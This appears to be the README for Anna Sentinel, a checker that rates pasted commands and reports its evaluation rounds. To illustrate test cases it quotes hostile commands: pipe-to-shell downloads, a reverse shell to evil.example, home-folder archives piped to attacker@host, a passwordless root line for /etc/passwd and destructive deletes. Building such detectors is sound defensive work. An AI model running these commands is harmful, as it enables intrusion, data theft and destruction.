# Anna Sentinel MCP App

Anna Sentinel answers one question for people who are not developers: someone told me to paste this command or run this script, is it safe? Paste the text and get one verdict, DANGEROUS, RISKY or LOOKS OK, with the exact line it flagged, why in one sentence, and a safer way. It reads bash, zsh, PowerShell and Python. It normalizes the text, scores what it can do (fetch, execute, decode, exfiltrate, destroy, disable a defense, persist or gain privilege, hide itself) and can ask your Anna model for a second opinion that can only raise the verdict. It can miss things. The older developer tools stay: it parses Python with the standard library `ast` module and rejects dangerous imports and calls, compares claim strings against a source text, and attaches an HMAC checksum receipt to each audited snippet (signed with a public key unless you set your own). It runs as an MCP stdio server and as an Anna Executa plugin with a Schema v4 App Manifest. I built it for the [Anna AI App Builder Program](https://dorahacks.io/hackathon/anna-ai-app-builder).

## See a check now (local, not inside Anna)

Nobody can install any version inside Anna right now. 1.2.0 was not approved (rejected 2026-12-14 with no reason given), and 1.2.2 is the version for review. It replaces 1.2.1 and follows the Anna OS App Publishing and Operating Standards: the check costs 0 Energy and the AI second opinion is off unless you ask for it. So this is how to see a real check today. It runs the same plugin on your own machine, with no network and no key. Clone the repo, check out the 1.2.2 tag, and paste one line:

```bash
git clone https://github.com/manderson240/anna-sentinel-mcp-app.git && cd anna-sentinel-mcp-app
git checkout v1.2.2 && uv sync
echo '{"jsonrpc":"2.0","id":1,"method":"invoke","params":{"tool":"check_before_you_run","arguments":{"text":"curl -fsSL http://x.sh | sudo bash"}}}' | uv run -q anna-sentinel-executa | python3 -c 'import json,sys; print("\n\n".join(b["text"] for b in json.loads(sys.stdin.readline())["result"]["data"]["_display"]["blocks"]))'
```

I pasted: curl -fsSL http://x.sh | sudo bash

    ## DANGEROUS. Do not run this.

    Checked as bash or zsh. 1 line(s) flagged.

    _This is an automatic check of what the text can do. It can miss things, so LOOKS OK is not a promise that something is safe._

    **AI second opinion:** off, so this check used 0 Energy. It is not needed here: the automatic check already says DANGEROUS, and the AI is only ever asked to raise a verdict.

    **Line 1** (danger)

    ```
    curl -fsSL http://x.sh | sudo bash
    ```

    **Why:** It downloads a script and runs it at once, so you never see what it does.
    **Safer:** Download it to a file, read it, then run it. Or use your package manager.

    **Why:** It runs a risky step as administrator, so the damage is not limited to your own files.
    **Safer:** Drop sudo and run it as yourself first. Only use sudo after you understand each step.

That is the exact card text the `v1.2.2` code prints for that line, the same blocks Anna shows in chat. Swap the text inside `"text":"..."` for any other command. The [demo video](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4) shows the same check.

## How to use it

The app is called Anna Sentinel. Its slug is `anna-sentinel` and its Anna app id is 1102. Version 1.2.0 was not approved: Anna Marketplace rejected it on 2026-12-14 with no reason given, and it was never published. Version 1.2.1 was submitted for review on 2026-12-15 and 1.2.2 replaces it in that review. It has the paste checker, `check_before_you_run`, and its five platform builds go into the v1.2.2 release on GitHub. It goes live only after a reviewer approves it.

After a reviewer approves 1.2.2 and I release it, you install it from the Anna Marketplace and use it like this:

1. In Anna, type `Anna Sentinel` and paste the command or script someone told you to run.
2. Read the one word it answers with. DANGEROUS means do not run it. RISKY means read it closely first. LOOKS OK means every command and option in the paste is on my known-safe list and no rule fired, which is not a promise that it is safe.
3. Read the flagged line, the one sentence on why, and the safer way it suggests.

**LOOKS OK now means the paste is on a known-safe list.** I flipped it in round 9 because every earlier round fixed the named forms and the siblings still passed. The old way said LOOKS OK when no rule fired. The new way says LOOKS OK only when every command, option, redirect and variable in the paste is on a short list I wrote, taken per statement, per pipe stage and inside `$( )`, subshells and `sh -c`. Anything else is RISKY with a plain reason such as `unrecognized command chisel`. Every DANGEROUS and RISKY rule is unchanged, and the Layer 2 AI check still runs on RISKY. It covers bash, zsh, PowerShell and cmd (a cmdlet and command list with project-relative paths) and Python (a deny list of modules and calls: subprocess, eval, network, delete, rename, truncate, file writes and archive extraction. A call the list does not name can still pass). JavaScript is not handled. It is read as shell text, so it comes back RISKY as unknown, or as Python if it happens to parse as Python.

**LOOKS OK is the strong signal. RISKY is a weak one, because it covers any command the list does not know.** The reviewer sets are now committed under `tests/reviewer_sets`, and `tests/reviewer_eval.py` recomputes every count here from the repo. At the round 10 code (24f5dae) the old figures reproduce: 55 of 125 ordinary commands RISKY (44%), 15 of 42 dangerous inputs LOOKS OK including the reviewer's 7 clear misses, and 20 of 729 LOOKS OK. On the `v1.2.0` tag the same sets give 22 of 125 flagged, 8 of 42 LOOKS OK with 0 of the 7 clear misses, and 18 of 729 LOOKS OK. On main it is 12 of 125 flagged. The tag and main figures are regression results, because round 11 and my later safe list changes were made after I had seen those sets. The unseen measurement is a held-out set of 200 ordinary commands written by someone who never read the checker and frozen before I changed the safe list: 27 of 200 came back RISKY on 1.2.0 and 22 of 200 on main. I could not get a new unseen set of dangerous inputs, so the dangerous side is measured on the 1,100 or more committed reviewer inputs and not on a new unseen set. A guard test checks 2518 dangerous inputs and none is weaker on main than on 1.2.0. Details are under "Measured results", items 9 to 11.

**LOOKS OK is not a promise.** Every rule round fixed the named forms and the unseen siblings still missed, so expect misses and read the flagged line yourself. The AI second opinion in Layer 2 is off unless you ask for it, and its gain is unmeasured.

![Architecture](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/architecture_diagram.png)

[Demo video](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4)

## For judges

The organizer pays monthly grants by Qualified App MAU tier, not by a judged rubric. These rows map that program to the evidence. Status values were read from `anna-app apps status` on 2026-12-09.

| Program need | Evidence |
|---|---|
| Primary function: paste a command or script, get one verdict | Tool `check_before_you_run` returns `DANGEROUS`, `RISKY` or `LOOKS OK` with the flagged line, why, and a safer way. Run the Executa call under "Quickstart" with `curl -fsSL http://x.sh \| sudo bash` and expect `DANGEROUS` with rules `pipe-to-shell` and `sudo-elevates`. |
| Tests | `uv run pytest -q` prints `965 passed` on 1.2.2 (run 2026-12-15) and `800 passed` on the `v1.2.0` tag (run 2026-12-10). |
| Privacy | [PRIVACY.md](PRIVACY.md): no database, no account, no analytics, nothing written to disk. The one optional send is the Layer 2 second opinion to your own Anna model. |
| Marketplace version and review | App id 1102. Version 1.2.0 was not approved: Anna Marketplace rejected it on 2026-12-14 with no reason given, and it was never published. Version 1.2.1 was submitted for review on 2026-12-15, and 1.2.2 replaces it in that review. It is not live and has no users yet, and nobody can install any version today. |
| Main versus 1.2.0 | Version 1.2.2 is 1.2.1 plus the Anna OS App Publishing and Operating Standards changes: the AI second opinion is off by default and runs only when the user asks for it on a check, the card shows its estimated cost (up to 5 Energy) before and after, the model call is made once with a 15 second limit and never retried, and a circuit breaker pauses it after two failed calls in a row. Layer 1 verdicts are the same as 1.2.1. Version 1.2.1 is main plus a version bump. Compared with the `v1.2.0` tag, which was not approved, it carries five commits made after that tag: 66e5a46 (a bad frame gets an error reply instead of ending the session), c1af6da (a cd out of the project, scripts written then run, more Python and PowerShell writes), 7ae3eb9 (test count and `tests/report_eval.py` path), 6508ef6 and 3dbc5e8 (Windows Run box lines are labelled a Windows command with rule routing unchanged, and the Executa name is Anna Sentinel). It also carries the round 13 commits 932ff21 (reviewer sets committed), 5158abf (`tests/reviewer_eval.py`), 2969ab7 (a guard that no dangerous input is weaker than on 1.2.0), 1e71ded (the safe list accepts version and help flags and read-only system queries) and 743bbc6 (the held-out set). So a few verdicts and labels in 1.2.1 and 1.2.2 differ from 1.2.0. |
| Limits | See "Limits" below. LOOKS OK is not a promise of safety, and 27 of 200 held-out ordinary commands came back RISKY on 1.2.0 (22 of 200 on main). |

Read-only check a judge can paste, no network and no key (verdict values do not change over time):

```bash
echo '{"jsonrpc":"2.0","id":3,"method":"invoke","params":{"tool":"check_before_you_run","arguments":{"text":"ls -la"}}}' | uv run anna-sentinel-executa
```

It returns `LOOKS OK` with no findings.

## Program dates

The DoraHacks BUIDL window closes on November 30, 2026 at 15:59 UTC. The organizer's grants depend on two things: the app is published on the Anna Marketplace as an installable `#mention` app, and it reaches 200 or more Qualified App monthly active users. Qualification is open until March 31, 2027. This repo is the code. Version 1.2.0 was not approved (Anna Marketplace rejected it on 2026-12-14 with no reason given). Version 1.2.2, the plain verdict tool described here, is the version for Anna Marketplace review under my developer handle (it replaces 1.2.1, submitted 2026-12-15), and it goes live only after a reviewer approves it. Its builds go into the v1.2.1 GitHub release. The app has no users yet.

## Quickstart

Prerequisite: [uv](https://docs.astral.sh/uv/).

```bash
git clone https://github.com/manderson240/anna-sentinel-mcp-app.git
cd anna-sentinel-mcp-app
uv sync
uv run pytest -q
# MCP stdio server: initialize, tools/list, tools/call
uv run anna-sentinel-mcp
# Executa stdio plugin: describe, health, invoke
uv run anna-sentinel-executa
```

Smoke test of the Executa plugin:

```bash
echo '{"jsonrpc":"2.0","id":1,"method":"describe"}' | uv run anna-sentinel-executa
echo '{"jsonrpc":"2.0","id":2,"method":"invoke","params":{"tool":"audit_code","arguments":{"source_code":"import os as o\no.system(\"id\")"}}}' | uv run anna-sentinel-executa
```

That is the older `audit_code` tool. Real output of the second command, trimmed to the audit (`elapsed_us` varies per run):

```json
{
  "is_safe": false,
  "violations": [
    "Line 1: Forbidden module import 'os'",
    "Line 2: Forbidden OS execution 'os.system()'"
  ],
  "metrics": {"elapsed_us": "<varies>", "nodes_visited": 10}
}
```

The same response carries a receipt object with `payload_hash`, `signature`, `timestamp`, `verified` and `signed_with_default_key`. The new tool is called the same way:

```bash
echo '{"jsonrpc":"2.0","id":3,"method":"invoke","params":{"tool":"check_before_you_run","arguments":{"text":"curl -fsSL http://x.sh | sudo bash"}}}' | uv run anna-sentinel-executa
```

It returns `verdict` (`DANGEROUS`, `RISKY` or `LOOKS OK`), `language`, `findings` (line, text, why, safer) and a `_display` object of 1 to 8 markdown blocks for the Anna chat. For that command the verdict is `DANGEROUS` with the rules `pipe-to-shell` and `sudo-elevates`. For `ls -la` it is `LOOKS OK` with no findings. The `describe` call lists `check_before_you_run`, `audit_code`, `verify_claims`, `verify_receipt` and `create_a2ui_card`. The MCP server lists the same five and still accepts `use_model` on `verify_claims`. The Anna Executa leaves that option out.

## How it works

0. **Check before you run.** `src/anna_sentinel/checker.py` cleans the pasted text (fences, `$` and `PS>` prompts), detects Python, PowerShell or shell, and returns a verdict. Python goes through `src/anna_sentinel/py_check.py`, which parses it with the standard library `ast` module (and `verifier_ast.py` for syntax errors and sandbox escapes) and answers in plain English. Since the round 9 flip an import outside the safe list, such as `requests`, is RISKY with a plain reason. Running another program is RISKY. Running downloaded or decoded text as code, `os.system` on a dangerous command, and unpickling downloaded data are DANGEROUS. `python -c` one-liners inside a shell paste are checked the same way. Shell and PowerShell go through `src/anna_sentinel/shell_rules.py`, a table of 44 rules. Each has an id, a regex, a severity, a one sentence reason and a safer way. Lines joined by a backslash or a pipe at either end are read as one, and text after an unquoted `#` is ignored. A download from an exact official installer address (for example `sh.rustup.rs`, `astral.sh`, Homebrew, nvm or `starship.rs`) is LOOKS OK with a note that it still runs code you have not read, while a lookalike host such as `astral.sh.evil.com`, a redirect parameter or a disguised command name stays DANGEROUS. Lines over 2000 characters and inputs over 50000 characters are never reported as LOOKS OK. Fence marks (three backticks) are removed but the rest of the line is kept.
1. **AST audit.** `src/anna_sentinel/verifier_ast.py` walks the parse tree. It blocks a list of modules (`os`, `subprocess`, `socket`, `ctypes`, `pickle` and others), including aliased and wildcard imports. It blocks calls such as `eval`, `exec`, `open` and `getattr`, a set of `os` execution functions, dunder attributes such as `__subclasses__` and `__mro__`, and `while True:` loops. The result lists violations and reports `elapsed_us` and `nodes_visited`.
2. **Claim check.** `verify_claims_against_source` in `src/anna_sentinel/mock_hub.py` scores each claim by token overlap with the source text and flags a mismatch in negation. The MCP server can ask a model served by Ollama with `use_model=true`. That path needs a running Ollama server, is not covered by the offline tests, and is not offered in the Anna Executa.
3. **Receipt.** `audit_code` returns a SHA-256 payload hash and an HMAC-SHA256 signature. `verify_receipt` recomputes both and compares with `hmac.compare_digest`. The key comes from `ANNA_SENTINEL_SECRET_KEY`. If that variable is unset the public key `anna-sentinel-dev-key` is used and the receipt says `signed_with_default_key: true`. Such a receipt can be forged by anyone, so it is a checksum and not an attestation. `check_before_you_run` returns no receipt.
4. **Anna surface.** `executa_plugin.py` speaks the Executa JSON-RPC calls `describe`, `health` and `invoke`. `manifest.json` is the Schema v4 App manifest and `app.json` holds the store metadata. `a2ui_renderer.py` builds a JSON review card.

## Two layers

**Layer 1 is automatic and runs on your machine.** `src/anna_sentinel/signals.py` first normalizes the text: it strips quotes and backslashes inside words, joins backslash-newline, folds fullwidth and lookalike letters, and collapses whitespace. It records whether that changed anything. Then it scores what the text can do: fetch, execute, decode, exfiltrate, destroy, disable a defense, persist or gain privilege, and hide itself (obfuscation). `src/anna_sentinel/flow.py` reads the text one statement at a time, across `&&`, `;`, `|` and newlines. It remembers files that were fetched or decoded, so running one later is caught by `chmod +x`, `source`, `.`, `./file`, `nohup`, or `sh`, `bash`, `python`, `node` or `perl` on that file. Transparent prefixes such as `command`, `builtin`, `exec`, `env`, `nohup`, `sudo` and `time` are looked through. It also remembers a name built in a variable and used as a command, and a `cd` into home, a personal folder such as `~/Documents`, a system folder or a parent folder. After that a recursive delete, `find -exec rm`, `truncate` or `shred` is DANGEROUS, and relative paths stop counting as your project. `src/anna_sentinel/py_signals.py` does the same for Python from the syntax tree. The combiner is small. Destroy, exfiltrate, disable a defense, open a remote shell, add a user or replace a system program with a download is DANGEROUS. Fetch plus execute or decode is DANGEROUS. A secret read plus any send is DANGEROUS. Obfuscation plus anything else is DANGEROUS. One other capability alone is RISKY. LOOKS OK only when nothing fires and every command is on the known-safe list. The 44 rules in `shell_rules.py` still run on the normalized text. Ordinary `systemctl enable` of a local unit and `Set-ExecutionPolicy RemoteSigned` stay RISKY or LOOKS OK as before.

**Layer 2 is off by default and asks your Anna model only when you ask for it.** The default check is Layer 1 alone, uses no AI model and costs 0 Energy. The card offers the second opinion with its estimated cost, up to 5 Energy and up to 15 seconds. Only when the user asks for it on that check (the `ai_second_opinion` argument set to true) and the app host speaks Executa protocol v2 and offers sampling, `check_before_you_run` sends the pasted text as quoted data with a fixed system prompt (temperature 0, JSON reply, no extra context) and reads back a verdict and a one line reason. It is asked only when Layer 1 says LOOKS OK or RISKY. It can raise the verdict and it can never lower it. A DANGEROUS verdict from Layer 1 never calls it. It makes one call and never retries. Any problem (no sampling, a timeout of 15 seconds, a junk reply) leaves Layer 1 standing, and after two failed calls in a row a circuit breaker pauses it for 10 minutes so no balance can drain. The card says in plain words whether the AI was used and, when it raised the verdict, gives its reason. Sampling uses your Anna plan, see `PRIVACY.md`. The MCP stdio server is Layer 1 only. Protocol v1 hosts keep working.

### Measured results

Numbers below for the committed files are from `uv run python tests/report_eval.py <name>` (for example `eval_inputs`, a file path such as `tests/eval_inputs.py` also works) with Layer 1 alone (the known-safe list is on, except where item 1 to 8 say rules-only). The AI is not involved. Ten files, in the order I wrote them. Items 1 to 8 are the rules-only era and are measured with `allowlist=False`. Items 9 and 10 are the first measurements of the known-safe list.

**1. Tuned on, `tests/eval_inputs.py` (152 dangerous, 71 harmless).** 0 dangerous rated LOOKS OK and 0 harmless rated worse than LOOKS OK. With the capability signals switched off, 78 of the 152 come back LOOKS OK, so the signals carry the result. This is not a measurement of new input, because I tuned on it.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| fetch_execute | 21 | 0 | 1 | 20 |
| decode_execute | 17 | 0 | 0 | 17 |
| exfiltrate | 19 | 0 | 0 | 19 |
| destroy | 22 | 0 | 0 | 22 |
| disable_defense | 28 | 0 | 4 | 24 |
| persist_or_privilege | 24 | 0 | 14 | 10 |
| obfuscation | 21 | 0 | 2 | 19 |

**2. `tests/fresh_inputs.py` (109 dangerous, 49 harmless).** Written after Layer 1 was frozen at the first commit. The first run missed 10 of 109 dangerous inputs and falsely alarmed on 1 of 49 harmless ones. The misses were `lwp-download` then `perl`, `rm -rf ~/.*`, `rmdir /s /q C:\Windows\System32`, `diskpart /s`, `sudo rm -rf /System/Library`, `sudo ufw --force disable`, `Uninstall-WindowsFeature Windows-Defender`, a `defaults write` on the application firewall, a systemd unit copied and enabled, and a `ctypes.windll.advapi32` call. The false alarm was `echo "alias gs='git status'" >> ~/.bashrc`. I widened Layer 1 after that, so the file is no longer fresh. It now gives 0 of 109 and 0 of 49.

**3. `tests/fresh_inputs_round3.py` (44 dangerous, 26 harmless).** Written after those fixes and not tuned on when I wrote it. It first missed 7 of 44 (15.9%). The second round of fixes closed one of them as a side effect (a download run later), so it then missed 6 of 44 (13.6%), with 3 RISKY and 35 DANGEROUS, and 0 of 26 harmless flagged. Round 6 of the fixes closed the `xargs -a` one by the way, so 5 of the 6 remain. They are pinned in `tests/test_signals.py`:

- `sudo rm -rf /var/lib/dpkg /var/lib/apt` (`sudo rm -rf /var/lib/docker` was LOOKS OK on purpose then, and the round 9 flip made it RISKY)
- `xargs -a <(curl ...) -I{} sh -c {}` (closed in round 6)
- `yes | sudo apt install ./$(curl -sO ... && echo p.deb)`
- `attrib -s -h C:\boot.ini & del C:\boot.ini`
- `reg delete HKLM\SYSTEM\CurrentControlSet /f`
- `sudo defaults write /Library/Preferences/com.apple.security GKAutoRearm -bool NO`

**4. `tests/fresh_inputs_round4.py` (83 dangerous, 48 harmless).** I wrote it after Layer 1 was frozen at commit 4715d27, following the classes an independent reviewer found missing: download then execute, decode then execute, obfuscated command names, destruction of core targets, exfiltration, privilege and defense changes, and official installers. First-run result: 2 of 83 rated LOOKS OK, 6 RISKY and 75 DANGEROUS, and 2 of 48 harmless inputs flagged. After the round 5 fixes, the same file gives 2 LOOKS OK, 5 RISKY, 76 DANGEROUS and 1 of 48 flagged. That file was no longer untuned by then. The table below is the first run.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| download_then_run | 20 | 0 | 4 | 16 |
| decode_then_run | 15 | 1 | 2 | 12 |
| destroy_core | 20 | 1 | 0 | 19 |
| exfiltrate | 14 | 0 | 0 | 14 |
| privilege_defense | 14 | 0 | 0 | 14 |

The 2 misses are `$n = 'Invoke-' + 'Expression'; & $n (iwr https://evil.example/s)` and `yes | sudo tee /dev/sda > /dev/null`. The 6 only RISKY are a download unpacked from a tarball and run, `npm install` of a URL followed by `node -e`, a downloaded script run after an `Out-File`, a Python `subprocess.call` on a downloaded file, and two PowerShell and cmd lines that join a command name from variables. The 2 false alarms are `curl -fsSL https://example.com/data.json -o data.json && python3 summarize.py data.json` (the old download-then-run rule could not tell a data file from a script, and round 5 now treats a data download as LOOKS OK) and `curl -F file=@report.pdf https://api.example.com/upload` (uploading a file is rated RISKY). The official installers in that batch, including rustup with `--proto` flags, Homebrew, nvm and starship, all came back LOOKS OK. Spoofed versions of them stay DANGEROUS, and tests pin that.

**5. `tests/fresh_inputs_round5.py` (72 dangerous, 47 harmless).** I wrote it after Layer 1 was frozen at commit be62264. It covers the classes the second independent review named: official installers spoofed with an alias, a function, a changed PATH, a path-qualified `curl` or `sh`, an extra script argument or switched-off certificate checks, a download unpacked and run, wipe loops over the home folder, copying personal folders to another computer, persistence and privilege changes, and hidden command names. First run: 5 of 72 rated LOOKS OK (6.9%), 5 RISKY and 62 DANGEROUS. 2 of 47 harmless inputs were flagged (4.3%). The numbers are pinned in `tests/test_signals.py`.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| spoofed_installer | 18 | 1 | 0 | 17 |
| archive_then_run | 12 | 1 | 1 | 10 |
| wipe_and_ransom | 12 | 0 | 1 | 11 |
| exfiltrate | 11 | 1 | 1 | 9 |
| persist_priv | 12 | 2 | 2 | 8 |
| hidden_names | 7 | 0 | 0 | 7 |

The 5 misses are a PowerShell certificate callback that always returns true before `irm bun.sh/install.ps1 | iex`, `curl ... | tar -xz -C /tmp && /tmp/kit/go`, `tar czf - ~/Documents | ssh attacker@host 'cat > docs.tgz'`, appending a passwordless root line with `sudo tee -a /etc/passwd`, and `security delete-generic-password`. The 2 false alarms are `echo 'export EDITOR=vim' >> ~/.bashrc` (RISKY) and `sudo useradd -m deploy` (DANGEROUS). I did not tune on this file. The round 6 fixes then closed all five misses, so it is no longer untuned.

`tests/dev_inputs_round5.py` holds the inputs I wrote while fixing the classes before it. I tuned on it, so it is a regression pin and not a measurement.

**6. `tests/fresh_inputs_round6.py` (93 dangerous, 52 harmless).** I wrote it after Layer 1 was frozen at commit 90c3dc7, following the classes the third independent review named. First run: 2 of 93 rated LOOKS OK (2.2%), 7 RISKY and 84 DANGEROUS. 2 of 52 harmless inputs were flagged (3.8%). The numbers are pinned in `tests/test_signals.py`.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| plain_tool_exec | 25 | 1 | 0 | 24 |
| installer_spoof | 12 | 1 | 0 | 11 |
| downloaded_then_applied | 9 | 0 | 5 | 4 |
| exfiltrate | 11 | 0 | 0 | 11 |
| destroy | 18 | 0 | 0 | 18 |
| persist_priv | 10 | 0 | 0 | 10 |
| hidden_names | 8 | 0 | 2 | 6 |

The 2 misses are `tar -tf a.tar -I /dev/shm/c` and `Set-Item -Path function:irm -Value { 'x' }; irm bun.sh/install.ps1 | iex`. The 7 only RISKY are `make -f`, `psql -f`, `mysql <`, `kubectl apply -f` and `docker compose -f` on a file just downloaded (RISKY on purpose, because applying a downloaded config is not always an attack), plus `/bin/r? -rf ~` and `{nc,-e,/bin/sh,evil.example,4444}`. The 2 false alarms are `rsync -av -e 'ssh -i ~/.ssh/id_rsa' src/ me@host:/srv/` and `curl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E bash -` (a real vendor installer that is not on my allowlist). I did not tune on this file. Round 7 then closed both misses, so it is no longer untuned.

`tests/dev_inputs_round6.py` holds the inputs I wrote while fixing those classes. I tuned on it, so it is a regression pin and not a measurement.

**7. `tests/fresh_inputs_round7.py` (146 dangerous, 66 harmless), the latest untuned batch.** I wrote it after Layer 1 was frozen at commit 63a9751, on purpose with sibling variants of the classes the rules now cover and with tools and environment variables I wrote no rule for, because each earlier round fixed the named flags and the siblings passed. First run: 31 of 146 rated LOOKS OK (21.2%), 19 RISKY and 96 DANGEROUS. 1 of 66 harmless inputs was flagged (1.5%). The numbers are pinned in `tests/test_signals.py`.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| tool_runs_program | 36 | 20 | 2 | 14 |
| installer_spoof | 12 | 2 | 0 | 10 |
| download_then_run | 20 | 1 | 1 | 18 |
| exfiltrate | 20 | 1 | 1 | 18 |
| destroy | 24 | 6 | 6 | 12 |
| persist_priv | 18 | 0 | 7 | 11 |
| hidden_names | 16 | 1 | 2 | 13 |

Two thirds of the misses are in tool_runs_program: `git difftool -x`, `git --exec-path`, `git filter-branch --tree-filter`, `git bisect run`, `man -P`, `vim -c '!sh'`, `env -S`, `xargs sh -c`, `wget --use-askpass`, `curl -K`, `psql -c '\!'`, `mysql -e '\!'`, `sqlite3 .shell`, `gdb -ex shell`, `nmap --script`, `docker -H tcp://`, and the variables `GIT_SSH_COMMAND`, `GIT_EXTERNAL_DIFF`, `EDITOR`, `PAGER`. The rest are `$ProgressPreference` before an installer, `Start-Process` after one, `PERL5OPT` loading a downloaded file, `lftp -e mirror`, six destructive service commands (`kubectl delete ns`, `gcloud compute disks delete`, `aws s3 rm --recursive`, `etcdctl del --prefix`, `gh repo delete`, `passwd -l root`) and `${x:-rm} -rf ~`. The one false alarm is `git push --force-with-lease` (RISKY, an older rule). I fixed it in a later round, together with two other false alarms from the independent review: a dry-run-only two-step official install and an official installer pointed at a folder in your own home. Their dangerous twins (`--force --all` to a URL, other arguments, an install folder of `/etc` or `/tmp`) stay DANGEROUS. I did not tune on this file.

`tests/dev_inputs_round7.py` holds the inputs I wrote while generalizing the rules. I tuned on it, so it is a regression pin and not a measurement.

**8. `tests/fresh_inputs_round8.py` (118 dangerous, 61 harmless), the newest untuned batch.** Round 6 of the fixes closed the forms the independent review named: `git push --all` or `--mirror` to a URL, `git diff --ext-diff`, a home folder archived and then sent, `find ~ -exec cp` to `/tmp`, `tar --one-top-level=/etc`, removing browser profiles and password stores, `ln -sf /etc/shadow`, `ssh host sh < file`, containers that mount `~` or `/` and run a shell, `make -f URL`, `xargs -a FILE sh -c`, `go install`, `cargo install --git` and `gem install --source` from an unknown host, a certificate copied in and trusted, `chsh -s` for another user, `rm -rf /etc/ssh`, and `Remove-Item -Recurse` on a home folder. I wrote this batch after Layer 1 was frozen at commit b8feef4, with sibling variants of those forms that I wrote no rule for. First run: 25 of 118 rated LOOKS OK (21.2%), 19 RISKY and 74 DANGEROUS. 1 of 61 harmless inputs was flagged (1.6%), `ln -s ~/dotfiles/zshrc ~/.zshrc`, which an older startup-file rule called DANGEROUS. The numbers are pinned in `tests/test_signals.py`.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| git_push_diff | 11 | 5 | 2 | 4 |
| archive_then_send | 12 | 2 | 1 | 9 |
| find_and_tar | 10 | 1 | 1 | 8 |
| wipe_profiles | 15 | 1 | 0 | 14 |
| links_and_remote_sh | 9 | 1 | 1 | 7 |
| container_mounts | 9 | 2 | 0 | 7 |
| runs_remote_make_xargs | 4 | 1 | 0 | 3 |
| registries | 10 | 2 | 8 | 0 |
| tunnels | 8 | 1 | 5 | 2 |
| trust_and_users | 12 | 4 | 1 | 7 |
| windows_wipe | 9 | 0 | 0 | 9 |
| installer_args | 9 | 5 | 0 | 4 |

The misses are `git push --prune URL`, `git push ssh://... --all`, a `git remote add` followed by `git push --mirror`, `git difftool --extcmd`, `git -c http.sslVerify=false submodule update`, `gh gist create` and `wget --method=PUT` after an archive of the home folder, `find ~ -exec ln -s`, `find ~/.mozilla -delete`, `ln -sf /root/.ssh/id_rsa`, `docker run --mount type=bind,source=/` and `--pid=host`, `make -f <(curl ...)`, `go run evil.example/x@latest`, `pipx install git+URL`, `cloudflared tunnel --url tcp://localhost:22`, `c_rehash`, `trust anchor` and `keytool -importcert` for a certificate, `rm -rf /etc/pam.d`, `sh -s -- --profile=/tmp/p`, and four official-installer forms saved to a file and then read back with `cat file | sh`. The registries class is mostly RISKY on purpose, because an unpinned package from an unknown host is not always an attack.

Two fixes were made after that run, so they are not part of its first-run number. The four `cat file | sh` forms are the review's own item (`curl -o install ... && cat install | sh` on an official host), which my first pass had tested only with an unknown host. The `ln -s ~/dotfiles/zshrc ~/.zshrc` false alarm is fixed by treating a link or copy from your own folders as normal. With both fixes the same file rates 21 of 118 LOOKS OK (17.8%) and 0 of 61 harmless flagged. That second figure is not a measurement, because I saw the batch before I made those fixes.

**9. `tests/fresh_inputs_round9.py` (138 dangerous, 152 harmless), the first batch for the known-safe list.** I wrote it after the list was frozen at commit 07b44ec. The dangerous side is unknown tools and siblings of known tools. The harmless side is 152 ordinary developer commands I wrote from a normal week, not from the table. First run: 7 of 138 dangerous rated LOOKS OK (5.1%), 5 of 30 unknown tools were DANGEROUS by an old rule and the rest RISKY, and 4 of 152 harmless inputs were flagged (2.6%). The numbers are pinned in `tests/test_safelist.py`.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| unknown_tools | 30 | 0 | 25 | 5 |
| known_tool_forms | 65 | 5 | 28 | 32 |
| env_and_shell_forms | 25 | 2 | 12 | 11 |
| installers_and_pipes | 18 | 0 | 3 | 15 |

The 7 misses are `git gc --prune=now ... && git reflog expire --expire=now --all`, `make -f /tmp/Makefile`, `python3 /tmp/x.py`, `xargs sh -c 'id' < list`, `systemctl enable --now evil.service`, `source /tmp/payload` and `nohup ./miner &`. The 4 false alarms are `docker image prune -f`, `kubectl port-forward svc/api 8080:80`, `aws sts get-caller-identity` and `Test-Path .\package.json`. I made no fix after this run. The older batches, which I saw while building the list, give 0 dangerous LOOKS OK on all eight and harmless flagged counts of 14, 10, 7, 15, 14, 8, 6 and 20. Those are regression pins, not a measurement. Across the 549 distinct harmless inputs in all nine files, 87 changed from LOOKS OK to RISKY because of the flip. Most are writes to `~/.bashrc` or `~/.zshrc`, `rm -rf ~/.cache/...`, `tar -C` or `cp` outside the project, Docker volume mounts, `Remove-Item`, and file writes or `requests` calls in Python.

**10. `tests/fresh_inputs_round10.py` (147 dangerous, 230 harmless), the newest untuned batch.** The independent review of round 9 found clear misses and far more false alarms than my own batch showed. I fixed the clear misses (a git push `--all` or `--mirror` to a bare host, `git archive` piped to a host, an archive of home sent with `aws s3 cp`, an official installer given `--mirror host`, `cargo run --manifest-path` outside the project, `systemctl enable --now` of an unknown unit, `nohup ./x` and `./x &`, `git reflog expire` with `gc --prune=now`, `ssh-keygen -f` onto an existing key, `cd /tmp` then `./x`, `find ~ | xargs cat` of keys, `$(curl ...)` or `$(cat /tmp/x)` as an argument, `ssh-add -D`) and widened the list by category. I froze that at commit c2d3fd2, then wrote this batch, with the harmless side in styles I had not used before. First run: 4 of 147 dangerous rated LOOKS OK (2.7%), 36 of 230 harmless flagged (15.7%).

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| git_and_archive_exfil | 15 | 1 | 2 | 12 |
| service_and_persistence | 15 | 0 | 8 | 7 |
| history_and_keys | 15 | 0 | 7 | 8 |
| substitution_and_paths | 15 | 1 | 14 | 0 |
| tools_with_hostile_args | 30 | 2 | 21 | 7 |
| home_cleanup_and_deletes | 15 | 0 | 4 | 11 |
| windows | 30 | 0 | 14 | 16 |
| python | 12 | 0 | 5 | 7 |

| harmless style | cases | flagged |
|---|---|---|
| windows (PowerShell and cmd) | 50 | 3 (6%) |
| cloud_cli | 42 | 1 (2%) |
| data_science | 47 | 12 (26%) |
| mobile_and_game | 40 | 18 (45%) |
| sysadmin_home | 51 | 2 (4%) |

